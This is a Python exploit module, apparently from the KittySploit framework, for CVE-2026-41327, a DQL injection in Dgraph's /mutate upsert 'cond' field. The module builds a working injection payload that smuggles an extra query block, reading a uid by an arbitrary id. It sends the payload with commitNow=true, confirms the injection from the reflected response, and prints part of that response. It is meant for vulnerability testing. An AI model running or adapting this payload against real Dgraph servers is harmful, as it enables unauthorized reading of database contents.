#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-41327 — Dgraph cond-field DQL injection on /mutate."""

from __future__ import annotations

import json
import secrets

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Dgraph CVE-2026-41327 DQL injection probe",
        "description": (
            "Appends query block in upsert cond to read uid by arbitrary id."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-41327"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-41327"],
        "tags": ["dgraph", "dql", "cve-2026-41327", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["sensitive_data", "vuln_proof"],
            "chain": {
                "suggested_followups": ["scanner/http/dgraph_cve_2026_41327_detect"],
            },
        },
    }

    def run(self):
        qname = "q" + secrets.token_hex(4)
        qnum = secrets.randbelow(900_000) + 100_000
        hex_uid = format(qnum, "x")
        cond = f"@if(uid(0x1))\n {qname}(func: uid({qnum})) {{ uid }}"
        payload = {
            "query": "{ q(func: uid(0x1)) { uid } }",
            "set": [],
            "cond": cond,
        }
        r = self.http_request(
            "POST",
            "/mutate?commitNow=true",
            headers={"Content-Type": "application/json"},
            data=json.dumps(payload),
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            print_error("/mutate failed")
            return False
        body = r.text or ""
        needle = f'"{qname}":[{{"uid":"0x{hex_uid}"}}]'
        needed = ('"queries":{', '"server_latency":', needle)
        if not all(n in body for n in needed):
            print_error("Injected query block not reflected")
            return False
        print_success("Dgraph cond-field DQL injection confirmed")
        print_status(body[:700])
        self.set_info(severity="critical", cve="CVE-2026-41327", qname=qname)
        return True